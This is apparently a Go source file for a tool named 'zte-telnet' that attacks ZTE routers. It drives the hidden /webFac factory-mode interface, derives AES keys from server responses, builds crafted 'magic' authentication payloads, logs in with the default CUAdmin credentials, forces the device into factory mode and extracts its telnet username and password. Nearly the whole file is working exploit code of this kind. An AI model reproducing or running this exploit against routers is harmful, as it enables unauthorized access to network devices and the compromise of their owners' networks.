package main

import (
	"bytes"
	"crypto/cipher"
	"encoding/hex"
	"errors"
	"flag"
	"fmt"
	"io"
	"log"
	"math/rand"
	"net/http"
	"strings"
	"time"

	"zte-telnet/internal/pwn"
)

type Options struct {
	Addr     string
	Username string
	Password string
	MAC      string
}

var opt Options

var httpClient = &http.Client{Timeout: 5 * time.Second}

var (
	settleDelay     = 200 * time.Millisecond
	stateRetryDelay = 3200 * time.Millisecond
)

type httpResult struct {
	StatusCode int
	Body       []byte
}

func post(path string, data []byte) (*httpResult, error) {
	log.Println("POST >>", path)
	req, err := http.NewRequest(http.MethodPost, opt.Addr+path, bytes.NewReader(data))
	if err != nil {
		return nil, err
	}
	req.Header.Set("User-Agent", "zte")
	req.Header.Set("Content-Type", "text/plain")
	req.Header.Set("Referer", strings.TrimRight(opt.Addr, "/")+"/login.html")

	resp, err := httpClient.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()

	body, err := io.ReadAll(resp.Body)
	if err != nil {
		return nil, err
	}
	if len(body) > 0 {
		log.Println("<<", string(body))
	}
	return &httpResult{StatusCode: resp.StatusCode, Body: body}, nil
}

func postEncrypted(block cipher.Block, plain []byte) (*httpResult, error) {
	ciphertext, err := pwn.EncryptAES(block, plain)
	if err != nil {
		return nil, err
	}
	return post("/webFacEntry", ciphertext)
}

func decryptResponse(block cipher.Block, body []byte) ([]byte, error) {
	if len(body) == 0 {
		return nil, errors.New("empty encrypted response")
	}
	blockSize := block.BlockSize()
	n := len(body) / blockSize * blockSize
	if n == 0 {
		return nil, fmt.Errorf("encrypted response length %d is shorter than one AES block", len(body))
	}
	return pwn.DecryptAES(block, body[:n])
}

func openTelnet(pcMac []byte) error {
	rng := rand.New(rand.NewSource(time.Now().UnixNano()))
	return openTelnetAttempt(pcMac, rng, 0)
}

func openTelnetAttempt(pcMac []byte, rng *rand.Rand, attempt int) error {
	ms := int(time.Now().UnixMilli()) & 0x7fffffff
	rand60 := rng.Intn(60)

	_, _ = post("/webFac", []byte("SendSq.gch"))
	time.Sleep(settleDelay)

	r1, err := post("/webFac", []byte("RequestFactoryMode.gch"))
	if err != nil {
		log.Println("RequestFactoryMode error:", err)
	} else if r1.StatusCode != 200 {
		if attempt == 0 {
			log.Printf("RequestFactoryMode returned HTTP %d; waiting %v before restarting", r1.StatusCode, stateRetryDelay)
			time.Sleep(stateRetryDelay)
			return openTelnetAttempt(pcMac, rng, 1)
		}
		return fmt.Errorf("RequestFactoryMode: HTTP %d", r1.StatusCode)
	}
	time.Sleep(settleDelay)

	r2, err := post("/webFac", []byte(fmt.Sprintf("SendSq.gch?rand=%d\r\n", rand60)))
	if err != nil {
		return err
	}
	if r2.StatusCode != 200 {
		return fmt.Errorf("SendSq: HTTP %d", r2.StatusCode)
	}

	branch, err := pwn.DetectBranch(r2.Body)
	if err != nil {
		return err
	}

	var seed int
	var serverMAC []byte
	switch branch {
	case pwn.BranchC:
		seed, serverMAC, err = pwn.ParseReRandResponse(r2.Body, rand60)
		if err != nil {
			return err
		}
		log.Println("server mac", hex.EncodeToString(serverMAC))
	case pwn.BranchB:
		seed, err = pwn.ParseNewRandResponse(r2.Body, rand60)
		if err != nil {
			return err
		}
	case pwn.BranchA:
		seed = rand60
	default:
		return fmt.Errorf("unsupported branch %q", branch)
	}

	block, err := pwn.GenerateAesKey(branch, seed)
	if err != nil {
		return err
	}
	log.Printf("branch=%s seed=%d rand60=%d", branch, seed, rand60)

	version := "50"
	if branch == pwn.BranchC {
		version = "76"
	}

	switch branch {
	case pwn.BranchA:
		log.Println("SendInfo skipped for branch A")
	case pwn.BranchB:
		plain, words, err := pwn.BuildMagicSendInfo(pcMac)
		if err != nil {
			return err
		}
		if len(words) != 12 {
			return fmt.Errorf("internal error: magic SendInfo has %d words, want 12", len(words))
		}
		r3, err := postEncrypted(block, []byte(plain))
		if err != nil {
			return err
		}
		if r3.StatusCode != 200 {
			return fmt.Errorf("SendInfo: HTTP %d", r3.StatusCode)
		}
	case pwn.BranchC:
		plain, words, err := pwn.BuildV3SendInfo(serverMAC, pcMac, rng)
		if err != nil {
			return err
		}
		if len(words) != 34 {
			return fmt.Errorf("internal error: V3 SendInfo has %d words, want 34", len(words))
		}
		if !pwn.VerifyDoCheckClient(words, pcMac, seed, serverMAC) {
			return errors.New("V3 SendInfo failed local device-side verification")
		}
		r3, err := postEncrypted(block, []byte(plain))
		if err != nil {
			return err
		}
		if r3.StatusCode == 401 {
			return errors.New("SendInfo: HTTP 401 (MAC mismatch; check the -mac value)")
		}
		if r3.StatusCode != 200 {
			return fmt.Errorf("SendInfo: HTTP %d", r3.StatusCode)
		}
	}

	auth := []byte(fmt.Sprintf("CheckLoginAuth.gch?time%d&version%s&user=%s&pass=%s",
		ms, version, opt.Username, opt.Password))
	r4, err := postEncrypted(block, auth)
	if err != nil {
		return err
	}
	body4, decErr := decryptResponse(block, r4.Body)
	switch {
	case r4.StatusCode == 200 && decErr == nil && bytes.HasPrefix(body4, []byte("FactoryMode.gch")):
		// Step 4 accepted; continue to FactoryMode.
	case r4.StatusCode == 400 && decErr == nil && bytes.Contains(body4, []byte("State_WebFac")) && attempt == 0:
		log.Printf("CheckLoginAuth returned stale state; waiting %v before restarting", stateRetryDelay)
		time.Sleep(stateRetryDelay)
		return openTelnetAttempt(pcMac, rng, 1)
	case r4.StatusCode == 401:
		return errors.New("CheckLoginAuth: HTTP 401 (credentials rejected)")
	case decErr != nil:
		return fmt.Errorf("CheckLoginAuth: HTTP %d, decrypt response: %w", r4.StatusCode, decErr)
	default:
		return fmt.Errorf("CheckLoginAuth: HTTP %d, unexpected response %q", r4.StatusCode, string(body4))
	}

	factoryMode := []byte(fmt.Sprintf("FactoryMode.gch?time%d&mode=2&user=notused", ms))
	r5, err := postEncrypted(block, factoryMode)
	if err != nil {
		return err
	}
	if r5.StatusCode != 200 {
		return fmt.Errorf("FactoryMode: HTTP %d", r5.StatusCode)
	}
	body5, err := decryptResponse(block, r5.Body)
	if err != nil {
		return fmt.Errorf("FactoryMode: decrypt response: %w", err)
	}
	usr := extractParam(body5, "user")
	pwd := extractParam(body5, "pass")
	if usr == "" || pwd == "" {
		return fmt.Errorf("FactoryMode response did not contain telnet credentials: %q", string(body5))
	}
	log.Println("Telnet", usr, pwd)
	return nil
}

// extractParam extracts a raw `key=value` field up to the next `&` without
// URL-decoding it, so passwords containing `%` are preserved verbatim.
func extractParam(body []byte, key string) string {
	marker := []byte(key + "=")
	idx := bytes.Index(body, marker)
	if idx < 0 {
		return ""
	}
	rest := body[idx+len(marker):]
	if end := bytes.IndexByte(rest, '&'); end >= 0 {
		rest = rest[:end]
	}
	return string(rest)
}

func parseMac(s string) ([]byte, error) {
	if s == "" {
		return nil, errors.New("empty mac")
	}
	return pwn.ParseMac(s)
}

func main() {
	flag.StringVar(&opt.Addr, "addr", "http://192.168.1.1", "ZTE router address")
	flag.StringVar(&opt.Username, "username", "CUAdmin", "ZTE router username")
	flag.StringVar(&opt.Password, "password", "CUAdmin", "ZTE router password")
	flag.StringVar(&opt.MAC, "mac", "", "your pc mac address")
	flag.Parse()
	pcMac, err := parseMac(opt.MAC)
	if err != nil {
		flag.Usage()
		log.Fatal(err)
	}

	err = openTelnet(pcMac)
	if err != nil {
		log.Fatal(err)
	}
}
